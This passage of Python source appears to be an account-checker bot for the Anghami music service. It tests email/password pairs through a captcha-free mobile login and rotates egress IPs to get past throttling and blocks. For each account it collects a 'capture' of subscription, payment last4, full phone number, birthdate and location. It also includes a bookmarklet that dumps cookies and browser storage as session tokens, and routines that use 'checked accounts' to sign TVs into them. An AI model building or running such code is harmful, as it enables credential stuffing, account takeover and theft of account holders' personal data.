        "family_members", "memberscount",
        "activecompanions", "active_companions"})
    downloads = _deep(extras.get("downloads") or {},
                      {"downloads", "downloadcount",
                       "downloads_count", "count"})
    playlists = _deep(extras.get("playlists") or {},
                      {"playlists"})
    if playlists is None:
        playlists = _deep(merged, {"playlistcount",
                                   "playlists_count"})
    account_id = _deep(merged, {"anid", "userid", "user_id"})
    login_method = _deep(auth or {}, {"method"})
    if login_method == "an":
        login_method = "an (email/password)"
    elif login_method == "msisdn":
        login_method = "msisdn (phone/password)"
    elif not login_method:
        login_method = "msisdn (phone/password)" \
            if is_phone_identifier(email) else \
            "an (email/password)"
    cap = {
        "email": email,
        "email_masked": _mask_email(
            _deep(merged, {"email"})) or
            _mask_identifier(email),
        "type": "PAID" if is_premium else "FREE",
        "plan": plan,
        "plan_label": plan,
        "is_gold": is_gold,
        "is_family": is_family,
        "is_student": is_student,
        "is_companion": is_companion,
        "plan_type": plantype,
        "plan_id": _deep(merged, {
            "planid", "plan_id", "subscriptionid",
            "subscription_id", "packageid", "package_id",
            "productid", "product_id"}),
        "status": status,
        "is_premium": is_premium,
        "plan_active": is_premium,
        "family_count": _count_of(family),
        "expiry": _fmt_date(expiry_raw),
        "days_left": _days_left(expiry_raw),
        "auto_renew": _boolish(_deep(merged, {
            "autorenew", "auto_renew", "isautorenew",
            "renewable"})),
        "trial": (False if str(_deep(merged, {
                "nevertokdirecttrial",
                "never_took_direct_trial",
                "doesnothavetrial"}) or "") in ("1", "true")
                else _boolish(_deep(merged, {
            "trial", "istrial", "free_trial", "freetrial",
            "intrial"}))),
        "trial_end": _fmt_date(_deep(merged, {
            "trialend", "trial_end", "trialexpiry"})),
        "payment_method": _deep(merged, {
            "paymentmethod", "payment_method", "paymethod",
            "billedvia", "billed_via", "store", "provider",
            "paymenttype", "billingtype", "paymentprovider",
            "payment_provider", "gateway", "channel",
            "platform", "storename", "store_name",
            "cardbrand", "card_brand", "brand"}),
        "payment_last4": last4,
        "price": _deep(merged, {"price", "amount",
                                "planprice", "amountpaid",
                                "amount_paid", "total", "cost"}),
        "currency": _deep(merged, {"currency",
                                   "currencycode",
                                   "currency_code"}),
        "operator_plan": _deep(extras.get("operator") or {},
                               {"plan", "name", "operator",
                                "status"}),
        "name": str(name) if name else None,
        "username": _deep(merged, {"user", "username"}),
        "user_id": account_id,
        "account_id": account_id,
        # Full phone only in bot result files (plain_capture);
        # card/summary use phone_masked.  Never in chat/report.
        "phone": phone_full,
        "phone_full": phone_full,
        "phone_masked": _mask_phone(phone_raw),
        "phone_verified": _boolish(_deep(merged, {
            "phoneverified", "phone_verified",
            "msisdnverified", "mobileverified",
            "isphoneverified", "hasvalidphone",
            "has_valid_phone"})),
        "email_verified": _boolish(_deep(merged, {
            "emailverified", "email_verified",
            "isemailverified", "activated"})),
        "country": _deep(merged, {"country", "countrycode",
                                  "country_code"}),
        "user_country": _deep(merged, {"usercountry",
                                       "user_country"}),
        "city": _deep(merged, {"city", "usercity"}),
        "language": _deep(merged, {"language", "lang",
                                   "musiclanguage"}),
        "timezone": _deep(merged, {"timezone", "tz"}),
        "gender": gender,
        "birthdate": _fmt_date(_deep(merged, {
            "birthdate", "dob", "dateofbirth", "birthday",
            "birth_date"})),
        "member_since": registered,
        "registered": registered,
        "registration_days": days_since,
        "days_since": days_since,
        "verified": _boolish(_deep(merged, {"verified"})),
        "login_method": login_method,
        "audio_quality": audio_q,
        "free_plus_features": _deep(merged,
                                    {"free_plus_features"}),
        "downloads_count": _count_of(downloads),
        "playlists_count": _count_of(playlists),
        "followers": _count_of(_deep(merged, {
            "followers", "followerscount", "followercount",
            "numfollowers"})),
        "following": _count_of(_deep(merged, {
            "following", "followingcount", "numfollowing"})),
        "devices_count": devices_count,
        "devices_list": devices_list,
        "offline_limit": _deep(merged, {"offlinelimit","offline_limit","downloadlimit","download_limit","maxdownloads","offlinesongs","offline_songs"}),
        "last_login": _fmt_date(_deep(merged, {"lastlogin","last_login","lastlogindate","lastseen","last_seen","lastactive"})),
        "acc_age_days": days_since,
        "anid": account_id,
        "live_check": "OK — logged in via requests",
        "checked_at": time.strftime("%Y-%m-%d %H:%M UTC",
                                    time.gmtime()),
    }
    if cap.get("operator_plan") in ("failed", "ok"):
        cap["operator_plan"] = None
    feats = []
    if str(_deep(merged, {"noad"})).lower() == "true":
        feats.append("No Ads")
    if str(_deep(merged, {"allowoffline"}) or "") not in ("", "0", "None"):
        feats.append("Offline")
    if str(_deep(merged, {"hqsetting"}) or ""):
        feats.append("HQ audio")
    if feats and not cap.get("free_plus_features"):
        cap["free_plus_features"] = ", ".join(feats)
    cap["login_days"] = _count_of(_deep(merged, {"logindays"}))
    cap["expired_flag"] = _boolish(_deep(auth or {}, {"expired"}))
    if cap["expired_flag"] is False and is_premium:
        cap["plan_active"] = True
    if not cap["country"]:
        cap["country"] = cap["user_country"]
    # Carrier/operator plans (Vodafone/Zain/Etisalat/Ooredoo) and
    # Companion variants seen in result packs: surface as plan name.
    op = cap.get("operator_plan")
    if isinstance(op, dict):
        # GEToperatorplan returns a subscribe OFFER for free users;
        # only a paid carrier subscription is a real operator plan.
        op = (op.get("operatorname") or op.get("operator")
              or op.get("name")) if is_premium else None
        cap["operator_plan"] = op
    if isinstance(cap.get("offline_limit"), (int, float)) and cap["offline_limit"] < 0:
        cap["offline_limit"] = None
    # Subscription source from tagsv2 (live 2026-12-13 Gold
    # Family EG: purchases/features empty, telco=NO,
    # osn=grace_period, osnplus=free_voucher_rest,
    # familyplan_eg=2, gift_yearly_eoy_2026=eg — expiry/payment
    # are simply not exposed for voucher/OSN/family-companion
    # subs; surface the source honestly instead of dashes only).
    tags = {}
    if isinstance(auth, dict) and isinstance(
            auth.get("tagsv2"), dict):
        tags = auth["tagsv2"]
    def _tag(key):
        v = tags.get(key)
        return None if v in (None, "", "(NULL)") else str(v)
    src_bits = []
    if _tag("osnplus"):
        src_bits.append("OSN+ voucher (%s)" % _tag("osnplus"))
    if _tag("osn"):
        src_bits.append("OSN (%s)" % _tag("osn"))
    if _tag("gift_yearly_eoy_2026"):
        src_bits.append("Gift yearly (%s)"
                        % _tag("gift_yearly_eoy_2026"))
    if _tag("familyplan_eg"):
        src_bits.append("Family EG plan")
    if _tag("eligibe_downgrade_gold"):
        src_bits.append("Gold via %s"
                        % _tag("eligibe_downgrade_gold"))
    telco_tag = _tag("telco")
    if telco_tag and telco_tag.upper() != "NO":
        src_bits.append("Telco (%s)" % telco_tag)
    cap["subscription_source"] = ", ".join(src_bits) or None
    cap["grace_period"] = _tag("gracePeriod") or _tag("grace")
    cap["churned"] = _tag("churned")
    purch = extras.get("purchases") or {}
    plist = purch.get("purchases") if isinstance(purch, dict) \
        else None
    cap["purchases_count"] = len(plist) \
        if isinstance(plist, list) else None
    if is_premium and not cap.get("expiry") and \
            cap["purchases_count"] == 0:
        cap["expiry"] = "— (not exposed by Anghami)"
    if is_premium and isinstance(op, str) and op.strip() and \
            any(c in op.lower() for c in ("vodafone","zain","etisalat","ooredoo","orange","stc","mobily")):
        if "plan" not in op.lower():
            op = op.strip() + " Plan"
        cap["plan"] = cap["plan_label"] = op
        if cap.get("auto_renew") in (None, True):
            cap["auto_renew"] = "Carrier (Monthly) via " + op.replace(" Plan","")
    return cap



def _apply_auth(client, auth):
    """Store session fields; sessionid (gateway sid) is
    preferred over socketsessionid (socket channel), both kept
    so TV approval can try each."""
    auth = auth or {}
    client.sessionid = str(auth.get("sessionid") or "")
    client.socketsessionid = str(
        auth.get("socketsessionid") or "")
    client.sid = client.sessionid or \
        client.socketsessionid or str(auth.get("sid") or "")
    client.reqkey = str(auth.get("reqkey") or "")
    client.reskey = str(auth.get("reskey") or "")
    client.userid = str(auth.get("anid")
                        or auth.get("userid") or "")


def _check_anghami_once(email, password, client=None):
    """One login attempt + full capture. Never raises for
    account/network failures; password never stored/output."""
    client = client or AnghamiClient()
    # Mobile (Android) route first: no captcha field.  Only
    # fall through to the web gateway when the password was
    # NOT tested (WAF/network), never after a verdict.
    mobile = getattr(client, "mobile_authenticate", None)
    if mobile is not None:
        try:
            verdict, detail, auth = mobile(email, password)
        except Exception as exc:
            verdict, detail, auth = None, "", {}
            mverdict, mdetail = _classify(0, {}, exc)
            verdict, detail = mverdict, mdetail
        if verdict is None and auth:
            _apply_auth(client, auth)
            extras = {}
            if client.reqkey and client.reskey:
                try:
                    if client.ensure_fingerprint():
                        for label, endpoint in (
                                ("profile", "GETprofile"),
                                ("purchases", "GETpurchases"),
                                ("downloads",
                                 "GETuserDownloadsDevices"),
                                ("operator",
                                 "GEToperatorplan"),
                                ("playlists",
                                 "GETplaylists")):
                            try:
                                st, payload = \
                                    client.encrypted_call(
                                        endpoint,
                                        {"userid":
                                         client.userid,
                                         "language": "en"})
                                if st == 200 and payload:
                                    extras[label] = payload
                            except Exception:
                                pass
                except Exception:
                    pass
            cap = build_capture(email, auth, extras)
            cap["live_check"] = \
                "OK — mobile API login (no captcha)"
            return {"alive": True, "verdict": "alive",
                    "detail": "", "capture": cap,
                    "token": client.state_token()}
        if verdict == "unactivated":
            cap = build_capture(email, {}, {})
            cap["plan"] = "Unactivated"
            cap["live_check"] = detail
            return {"alive": True, "verdict": "alive",
                    "detail": detail, "capture": cap,
                    "token": client.state_token()}
        if verdict not in ("bot_blocked", "network",
                           "network_timeout"):
            return {"alive": False, "verdict": verdict,
                    "detail": detail,
                    "capture": {"email": email,
                                "email_masked":
                                    _mask_identifier(email)},
                    "token": ""}
        # password not tested on mobile -> web fallback below
    try:
        if not client.ensure_fingerprint():
            return {"alive": False, "verdict": "gateway_rejected",
                    "detail": "Could not get an Anghami "
                              "fingerprint — password NOT "
                              "tested.",
                    "capture": {"email": email,
                                "email_masked":
                                    _mask_identifier(email)},
                    "token": ""}
        status, data = client.encrypted_call(
            "authenticate",
            {"m": "msisdn" if is_phone_identifier(email)
             else "an", "u": email,
             "p": urllib.parse.quote(password, safe=""),
             "output": "jsonhp", "devicename": "Web",
             "re_token": "", "udid": client.fingerprint,
             "language": "en", "lang": "en"},
            authenticate=True)
    except Exception as exc:
        verdict, detail = _classify(0, {}, exc)
        return {"alive": False, "verdict": verdict,
                "detail": detail,
                "capture": {"email": email,
                            "email_masked": _mask_identifier(email)},
                "token": ""}
    auth = data.get("authenticate") if isinstance(data, dict) \
        else None
    if status != 200 or not isinstance(auth, dict) or \
            data.get("error"):
        verdict, detail = _classify(status, data)
        err = data.get("error") if isinstance(data, dict) else None
        if isinstance(err, dict) and err.get("message"):
            detail += " (%s)" % str(err["message"])[:160]
        return {"alive": False, "verdict": verdict,
                "detail": detail,
                "capture": {"email": email,
                            "email_masked": _mask_identifier(email)},
                "token": ""}
    _apply_auth(client, auth)
    extras = {}
    for label, endpoint in (("profile", "GETprofile"),
                            ("purchases", "GETpurchases"),
                            ("downloads",
                             "GETuserDownloadsDevices"),
                            ("operator", "GEToperatorplan"),
                            ("playlists", "GETplaylists")):
        try:
            st, payload = client.encrypted_call(
                endpoint, {"userid": client.userid,
                           "language": "en"})
            if st == 200 and payload:
                extras[label] = payload
        except Exception:
            pass  # best effort — missing fields render —
    return {"alive": True, "verdict": "alive", "detail": "",
            "capture": build_capture(email, auth, extras),
            "token": client.state_token()}



def check_anghami_account(email, password, client=None):
    """Egress-rotating check: infra verdicts (one egress
    throttling/blocked, password NOT proven wrong) retry on the
    next owned egress, up to 3 egresses; real verdicts return
    immediately. A caller-supplied client = single attempt."""
    if client is not None:
        return _check_anghami_once(email, password, client)
    egress, last = None, None
    for _ in range(3):
        egress = _next_egress(exclude=egress)
        last = _check_anghami_once(
            email, password,
            AnghamiClient(session=_session(egress)))
        if last.get("verdict") not in INFRA_VERDICTS:
            return last
        _bench_egress(egress)
    return last


# ------------------------------------------------------------------ session import
# Session material (lava-anghami public docs, 2026-12-13):
# anghamiToken/session id from cookies + reqKey/resKey from
# local storage.  Exact localStorage key names vary by build,
# so the iPhone bookmarklet dumps document.cookie + all
# local/session storage and the parser deep-searches it.
SESSION_BOOKMARKLET = (
    "javascript:(function(){var o={anghami_session:1,"
    "url:location.href,cookies:document.cookie,"
    "localStorage:{},sessionStorage:{}};"
    "function c(s,d){for(var i=0;i<s.length;i++){"
    "var k=s.key(i),v=s.getItem(k);"
    "if(v&&v.length<50000)d[k]=v;}}"
    "try{c(localStorage,o.localStorage)}catch(e){}"
    "try{c(sessionStorage,o.sessionStorage)}catch(e){}"
    "var t=JSON.stringify(o);"
    "function done(){alert('Anghami session copied. Paste it "
    "in Notes or Files, then upload that file to the bot. "
    "Do not paste it in chat.')}"
    "if(navigator.clipboard&&navigator.clipboard.writeText){"
    "navigator.clipboard.writeText(t).then(done,function(){"
    "prompt('Copy this session JSON:',t);});}"
    "else{var a=document.createElement('textarea');a.value=t;"
    "document.body.appendChild(a);a.select();"
    "try{document.execCommand('copy');done()}"
    "catch(e){prompt('Copy this session JSON:',t)}"
    "a.remove();}})();")

_SESSION_KEY_MAP = {
    "reqkey": "reqkey", "requestkey": "reqkey",
    "reskey": "reskey", "responsekey": "reskey",
    "sid": "sid", "sessionid": "sid",
    "socketsessionid": "sid", "anghamitoken": "sid",
    "sessiontoken": "sid",
    "anid": "userid", "userid": "userid",
    "fingerprint": "fingerprint", "udid": "fingerprint",
    "email": "email",
}


def _norm_key(key):
    return re.sub(r"[^a-z0-9]", "", str(key).lower())


def _session_collect(obj, out, cookies, depth=0):
    if depth > 8 or obj is None:
        return
    if isinstance(obj, str):
        text = obj.strip()
        if text[:1] in "{[":
            try:
                _session_collect(json.loads(text), out, cookies,
                                 depth + 1)
                return
            except Exception:
                pass
        return
    if isinstance(obj, list):
        for item in obj:
            _session_collect(item, out, cookies, depth + 1)
        return
    if isinstance(obj, dict):
        # Cookie-export entry {name, value, domain}
        name = obj.get("name") or obj.get("Name")
        value = obj.get("value", obj.get("Value"))
        if name and value not in (None, ""):
            cookies[str(name)] = str(value)
            field = _SESSION_KEY_MAP.get(_norm_key(name))
            if field and not out.get(field):
                out[field] = str(value)
        for key, val in obj.items():
            field = _SESSION_KEY_MAP.get(_norm_key(key))
            if field and isinstance(val, (str, int)) and \
                    str(val).strip() and not out.get(field):
                out[field] = str(val).strip()
            if _norm_key(key) in ("cookies", "cookie") and \
                    isinstance(val, str):
                for part in val.split(";"):
                    if "=" in part:
                        cn, _, cv = part.partition("=")
                        cookies[cn.strip()] = cv.strip()
            _session_collect(val, out, cookies, depth + 1)


def parse_anghami_session(data):
    """Parse an uploaded Anghami session file.

    Accepts bookmarklet JSON, generic JSON cookie exports,
    Netscape cookie txt, and key=value lines.  Returns dict
    with sid/reqkey/reskey/userid/fingerprint/email/cookies,
    or None when no session material is present.  Values are
    never logged or echoed by callers.
    """
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    text = text.strip()
    if not text:
        return None
    out, cookies = {}, {}
    parsed = None
    if text[:1] in "{[":
        try:
            parsed = json.loads(text)
        except Exception:
            parsed = None
    if parsed is not None:
        _session_collect(parsed, out, cookies)
    else:
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            fields = line.split("\t")
            if len(fields) >= 7:  # Netscape cookie line
                cookies[fields[5].strip()] = fields[6].strip()
                continue
            m = re.match(r"^([A-Za-z0-9_\-\.]+)\s*[=:]\s*(.+)$",
                         line)
            if m:
                field = _SESSION_KEY_MAP.get(
                    _norm_key(m.group(1)))
                if field and not out.get(field):
                    out[field] = m.group(2).strip().strip('"')
                else:
                    cookies[m.group(1)] = m.group(2).strip()
    # Cookie-name fallbacks for the session id.
    if not out.get("sid"):
        for name, value in cookies.items():
            nk = _norm_key(name)
            if nk in _SESSION_KEY_MAP and \
                    _SESSION_KEY_MAP[nk] == "sid" and value:
                out["sid"] = value
                break
    if not out.get("sid"):
        for name, value in cookies.items():
            nk = _norm_key(name)
            if value and ("anghami" in nk or "session" in nk) \
                    and "token" in nk or nk.endswith("sid"):
                out["sid"] = value
                break
    out["cookies"] = cookies
    if not (out.get("reqkey") or out.get("reskey")
            or out.get("sid")):
        return None
    return out


def check_anghami_session(session, client=None):
    """Check an imported session (no password, no captcha).

    Uses gateway profile/purchases/devices/operator with the
    session req/res keys.  Alive only when Anghami returns
    account data without an error.
    """
    session = session or {}
    email = session.get("email") or ""
    base_cap = {"email": email,
                "email_masked": _mask_identifier(email)}
    if not (session.get("reqkey") and session.get("reskey")):
        return {"alive": False, "verdict": "session_incomplete",
                "detail": "Session file is missing reqKey/"
                          "resKey — run the bookmarklet again "
                          "on play.anghami.com after login, "
                          "then upload the new file.",
                "capture": base_cap, "token": ""}
    client = client or AnghamiClient(
        fingerprint=session.get("fingerprint") or "",
        sid=session.get("sid") or "",
        reqkey=session.get("reqkey") or "",
        reskey=session.get("reskey") or "",
        userid=str(session.get("userid") or ""))
    # Mocked clients in tests may need fields assigned.
    for attr in ("sid", "reqkey", "reskey", "userid"):
        if not getattr(client, attr, ""):
            setattr(client, attr,
                    str(session.get(attr) or ""))
    if session.get("fingerprint") and \
            not getattr(client, "fingerprint", ""):
        client.fingerprint = session["fingerprint"]
    extras, errors = {}, []
    try:
        if not client.ensure_fingerprint():
            return {"alive": False,
                    "verdict": "gateway_rejected",
                    "detail": "Could not get an Anghami "
                              "fingerprint — session NOT "
                              "tested.",
                    "capture": base_cap, "token": ""}
        for label, endpoint in (
                ("profile", "GETprofile"),
                ("purchases", "GETpurchases"),
                ("downloads", "GETuserDownloadsDevices"),
                ("operator", "GEToperatorplan"),
                            ("playlists", "GETplaylists")):
            try:
                st, payload = client.encrypted_call(
                    endpoint, {"userid": client.userid,
                               "language": "en"})
                if st == 200 and payload and \
                        not payload.get("error"):
                    extras[label] = payload
                elif payload and payload.get("error"):
                    errors.append(str(
                        (payload["error"] or {}).get(
                            "message") or st)[:120])
            except Exception as exc:
                errors.append(type(exc).__name__)
    except Exception as exc:
        verdict, detail = _classify(0, {}, exc)
        return {"alive": False, "verdict": verdict,
                "detail": detail, "capture": base_cap,
                "token": ""}
    merged = {}
    for payload in extras.values():
        if isinstance(payload, dict):
            merged.update(payload)
    has_account = bool(_deep(merged, {
        "plantype", "plan_type", "anid", "userid", "email",
        "fname", "user", "username"}))
    if not extras or not has_account:
        return {"alive": False, "verdict": "session_expired",
                "detail": "Anghami did not return account "
                          "data for this session — it may be "
                          "expired. Log in again on "
                          "play.anghami.com, run the "
                          "bookmarklet, and upload a fresh "
                          "file." + ((" (%s)" % errors[0])
                                    if errors else ""),
                "capture": base_cap, "token": ""}
    if not client.userid:
        client.userid = str(_deep(merged, {"anid", "userid"})
                            or "")
    found_email = _deep(merged, {"email"}) or email
    cap = build_capture(found_email or "", merged, extras)
    cap["live_check"] = "OK — session import (no password)"
    return {"alive": True, "verdict": "alive", "detail": "",
            "capture": cap, "token": client.state_token()}


# ------------------------------------------------------------------ TV
def _account_strength(account):
    cap = (account or {}).get("capture") or {}
    return (1 if cap.get("is_premium") else 0,
            cap.get("days_left") or 0)


def _error_info(data):
    """(code, message, status) from a gateway reply shape.

    Handles {"error": {"_attributes": {code, message}}},
    {"error": {code, message}} and dialog errors.  Message is
    Anghami's own text (no secrets); truncated.
    """
    data = data or {}
    attrs = data.get("_attributes") or {}
    err = data.get("error") or {}
    if isinstance(err, dict):
        ea = err.get("_attributes") or err
    else:
        ea = {}
    # Plain gateway shape carries top-level code/message;
    # encrypted shape nests them under error/_attributes.
    raw_code = ea.get("code")
    if raw_code in (None, "") and isinstance(err, dict):
        raw_code = err.get("code")
    if raw_code in (None, "") and data.get("error"):
        raw_code = data.get("code")
    code = "" if raw_code in (None, "") else str(raw_code)
    raw_msg = ea.get("message")
    if not raw_msg and isinstance(err, dict):
        raw_msg = err.get("message")
    if not raw_msg and data.get("error"):
        raw_msg = data.get("message")
    message = str(raw_msg or "")[:120]
    status = str(data.get("status") or attrs.get("status")
                 or "")
    return code, message, status


# Gateway envelope keys present on every reply (anonymous
# probes 2026-12-13: GETdevicecode ok and POSTdevicecode
# error-111 both carry them) — they say nothing by themselves.
_ENVELOPE_KEYS = {"angtime", "version", "webplayer",
                  "requesturi", "ua", "sentsid", "_xml",
                  "_text_len"}


def _shape_evidence(data, meta=None):
    """Keys/lengths only — never values/secrets/codes."""
    data = data or {}
    keys = sorted(str(k) for k in data.keys())[:14]
    parts = ["keys=[%s]" % ",".join(keys)]
    if data.get("_text_len") is not None:
        parts.append("textlen=%s" % data["_text_len"])
    elif data.get("_text") is not None:
        parts.append("textlen=%d" % len(data.get("_text")
                                         or ""))
    meta = meta or {}
    if meta.get("body_len") is not None:
        parts.append("bodylen=%s" % meta["body_len"])
    if meta.get("content_type"):
        parts.append("ctype=%s" % meta["content_type"])
    return " ".join(parts)


def _is_ambiguous_200(status, data):
    """HTTP 200, no error, no explicit ok, empty/minimal body.

    Live 2026-12-13: authed POSTdevicecode (enc + plain) both
    returned this, while every known failure shape carries an
    explicit error (111 login-again, dialog, status=failed)
    and known successes carry status=ok.  An empty/minimal
    200 therefore most likely means the approval was accepted
    with an empty body — or the params were ignored.  It is
    NOT proof of success and NOT a failure: verdict is
    approval_sent_unconfirmed and Mohamad checks the TV.
    """
    if status != 200:
        return False
    data = data or {}
    if data.get("error") or _is_explicit_ok(status, data):
        return False
    _code, _msg, dstatus = _error_info(data)
    if dstatus:  # failed/anything non-ok is explicit
        return False
    meaningful = {str(k) for k in data.keys()} - _ENVELOPE_KEYS
    if meaningful - {"_text", "_list"}:
        return False
    if len(data.get("_text") or "") > 40:
        return False
    return True


def _is_explicit_ok(status, data):
    code, _msg, dstatus = _error_info(data)
    if status != 200 or (data or {}).get("error"):
        return False
    return dstatus == "ok" or \
        (data or {}).get("success") is True


def try_anghami_tv_login(code, accounts, client_factory=None):
    """Approve a 6-char TV/device code with a checked account.

    Success only on an explicit ok from Anghami.  Attempts per
    account (strongest first, max 3 accounts): encrypted
    POSTdevicecode with sessionid, then socketsessionid, then
    a plain-body variant — covering the sid/param-name shapes
    the mobile app may use.  Verdicts come from Anghami's
    error code/message: 111/logoff = session_expired, an
    invalid/expired-code message on every variant =
    invalid_code, anything else = tv_not_proven with shape
    evidence (endpoint, variant, HTTP, error code/message —
    never the TV code value).
    """
    code = extract_anghami_code(code)
    if not code:
        return {"ok": False, "verdict": "invalid_code",
                "last_detail": "Send the 6-character code from "
                               "the TV (or a photo of its QR)."}
    accounts = sorted(accounts or [], key=_account_strength,
                      reverse=True)[:3]
    if not accounts:
        return {"ok": False, "verdict": "no_accounts",
                "last_detail": "0 checked accounts loaded."}
    evidence = []
    saw_invalid = saw_session = saw_unknown = False
    for account in accounts:
        client = (client_factory(account) if client_factory
                  else AnghamiClient.from_token(
                      account.get("token") or ""))
        try:
            if not client.ensure_fingerprint():
                evidence.append("fingerprint failed")
                saw_unknown = True
                continue
        except Exception as exc:
            verdict, detail = _classify(0, {}, exc)
            evidence.append(detail)
            saw_unknown = True
            continue
        sid_variants = []
        for label, value in (
                ("sessionid", getattr(client, "sessionid", "")),
                ("sid", getattr(client, "sid", "")),
                ("socketsessionid",
                 getattr(client, "socketsessionid", ""))):
            if value and value not in [v for _l, v in
                                       sid_variants]:
                sid_variants.append((label, value))
        if not sid_variants:
            sid_variants = [("sid", "")]
        attempts = [("enc/" + label, sid, True)
                    for label, sid in sid_variants[:2]]
        if hasattr(client, "plain_call"):
            attempts.append(
                ("plain/" + sid_variants[0][0],
                 sid_variants[0][1], False))
        for label, sid, encrypted in attempts[:4]:
            # Every plausible code param name in one shot —
            # the gateway ignores extras, and a missing param
            # name would otherwise look like an invalid code.
            params = {"code": code, "devicecode": code,
                      "device_code": code,
                      "activationcode": code, "pin": code,
                      "userid": getattr(client, "userid", ""),
                      "anid": getattr(client, "userid", ""),
                      "sid": sid,
                      "udid": getattr(client, "udid", "") or
                      getattr(client, "fingerprint", ""),
                      "devicetype": "tv",
                      "output": "jsonhp", "language": "en"}
            original_sid = getattr(client, "sid", "")
            client.sid = sid
            try:
                if encrypted:
                    status, data = client.encrypted_call(
                        "POSTdevicecode", params)
                else:
                    status, data = client.plain_call(
                        "POSTdevicecode", params,
                        method="post")
            except Exception as exc:
                verdict, detail = _classify(0, {}, exc)
                evidence.append("%s: %s" % (label, detail))
                if verdict in STOP_VERDICTS:
                    return {"ok": False, "verdict": verdict,
                            "last_detail":
                                "; ".join(evidence[-4:])}
                saw_unknown = True
                continue
            finally:
                client.sid = original_sid
            if _is_explicit_ok(status, data):
                return {"ok": True, "verdict": "ok",
                        "account": account,
                        "last_detail":
                            "POSTdevicecode %s explicit ok"
                            % label}
            shape = _shape_evidence(
                data, getattr(client, "last_meta", None))
            if _is_ambiguous_200(status, data):
                # Approval may have consumed the code — do
                # not burn other variants/accounts.  Not a
                # failure: Mohamad checks the TV screen.
                return {"ok": False,
                        "verdict":
                            "approval_sent_unconfirmed",
                        "account": account,
                        "last_detail":
                            "Anghami answered HTTP 200 with "
                            "no error and an empty/minimal "
                            "body (%s %s) — approval likely "
                            "sent. LOOK AT THE TV NOW: if it "
                            "signed in, it worked. If the "
                            "code is still showing after "
                            "~30s, send a screenshot of the "
                            "TV + this reply, then a fresh "
                            "code right after an /anghami "
                            "check." % (label, shape)}
            ecode, emsg, _dstatus = _error_info(data)
            evidence.append(
                "POSTdevicecode %s HTTP %s error %s: %s (%s)"
                % (label, status, ecode or "-",
                   emsg or "no message", shape))
            text = (ecode + " " + emsg).lower()
            if "captcha" in text or "recaptcha" in text:
                return {"ok": False, "verdict": "captcha",
                        "last_detail": "; ".join(evidence[-4:])}
            if status == 429 or ecode == "412":
                return {"ok": False,
                        "verdict": "rate_limited",
                        "last_detail": "; ".join(evidence[-4:])}
            if ecode == "111" or "login again" in text or \
                    "session" in text and status in (401, 403):
                saw_session = True
            elif any(w in text for w in
                     ("invalid", "expired", "not found",
                      "wrong code", "does not exist")):
                saw_invalid = True
            else:
                saw_unknown = True
    detail = "; ".join(evidence[-4:])
    if saw_invalid and not saw_unknown:
        return {"ok": False, "verdict": "invalid_code",
                "last_detail":
                    "Anghami did not recognise that code on "
                    "any approval variant (wrong/expired). "
                    "Shape: " + detail}
    if saw_session and not saw_invalid and not saw_unknown:
        return {"ok": False, "verdict": "session_expired",
                "last_detail":
                    "Anghami rejected the checked session "
                    "(error 111). Re-check the account with "
                    "/anghami, then immediately send a fresh "
                    "TV code to /anghamitv. Shape: " + detail}
    return {"ok": False, "verdict": "tv_not_proven",
            "last_detail":
                "Bot approval not proven yet. Shape: %s. "
                "Finish on your phone: Anghami app → "
                "Settings → Connect to another device → "
                "scan the TV QR. Then send a fresh TV "
                "code/photo right after an /anghami check "
                "to map it live." % (detail or "no reply")}



# ------------------------------------------------------------------ format
CAPTURE_GROUPS = [
    ("👑 Subscription", [
        ("Type", "type"), ("Plan", "plan"),
        ("Plan Type", "plan_type"), ("Plan ID", "plan_id"),
        ("Status", "status"),
        ("Premium (paid plan)", "is_premium"),
        ("Gold", "is_gold"), ("Family plan", "is_family"),
        ("Student plan", "is_student"),
        ("Plan active", "plan_active"),
        ("Family count", "family_count"),
        ("Expiry", "expiry"), ("Days left", "days_left"),
        ("Auto-renew", "auto_renew"), ("Trial", "trial"),
        ("Trial end", "trial_end"),
        ("Operator plan", "operator_plan"),
        ("Subscription source", "subscription_source"),
        ("Purchases count", "purchases_count"),
        ("Grace period", "grace_period"),
        ("Companion plan", "is_companion"),
        ("Offline limit", "offline_limit"),
        ("Free Plus features", "free_plus_features"),
    ]),
    ("💳 Payment", [
        ("Payment", "payment_method"),
        ("Payment last4", "payment_last4"),
        ("Price", "price"), ("Currency", "currency"),
    ]),
    ("👤 Identity", [
        ("Name", "name"), ("Username", "username"),
        ("User ID", "user_id"), ("Email", "email_masked"),
        ("Email verified", "email_verified"),
        ("Phone", "phone_full"),
        ("Phone verified", "phone_verified"),
        ("Country", "country"),
        ("User Country", "user_country"), ("City", "city"),
        ("Language", "language"), ("Timezone", "timezone"),
        ("Gender", "gender"), ("Birthdate", "birthdate"),
        ("Registered", "registered"),
        ("Days Since", "days_since"),
        ("Acc Age (days)", "acc_age_days"),
        ("Last Login", "last_login"),
        ("Login days", "login_days"),
        ("ANID", "anid"),
        ("Verified", "verified"),
        ("Login method", "login_method"),
        ("Audio quality", "audio_quality"),
    ]),
    ("📺 Devices & Library", [
        ("Devices count", "devices_count"),
        ("Devices list", "devices_list"),
        ("Downloads count", "downloads_count"),
        ("Playlists count", "playlists_count"),
        ("Followers", "followers"),
        ("Following", "following"),
    ]),
    ("🔑 Check", [
        ("Live check", "live_check"),
        ("Checked at", "checked_at"),
    ]),
]

CAPTURE_ROWS = [row for _h, rows in CAPTURE_GROUPS
                for row in rows]

_CARD_GROUPS = [
    ("Subscription", "crown", "👑", (
        "type", "plan", "plan_type", "plan_id", "status",
        "is_premium", "is_gold", "is_family", "is_student",
        "plan_active", "family_count",
        "expiry", "days_left", "auto_renew", "trial",
        "trial_end", "operator_plan", "subscription_source",
        "purchases_count", "is_companion",
        "offline_limit")),
    ("Payment", "card", "💳", (
        "payment_method", "payment_last4", "price",
        "currency")),
    ("Identity", "user", "👤", (
        "name", "username", "user_id", "email_masked",
        "email_verified", "phone_masked", "phone_verified",
        "country", "user_country", "city", "language",
        "gender", "birthdate", "registered", "days_since",
        "acc_age_days", "last_login", "anid",
        "verified", "login_method", "audio_quality")),
    ("Devices & Library", "tv", "📺", (
        "devices_count", "devices_list", "downloads_count",
        "playlists_count", "followers", "following")),
    ("Check", "key", "🔑", ("live_check", "checked_at")),
]

_CARD_LABELS = {key: label for label, key in CAPTURE_ROWS}
_CARD_LABELS["phone_masked"] = "Phone"


def _row_value(cap, key):
    value = (cap or {}).get(key)
    if value is None or value == "":
        return None
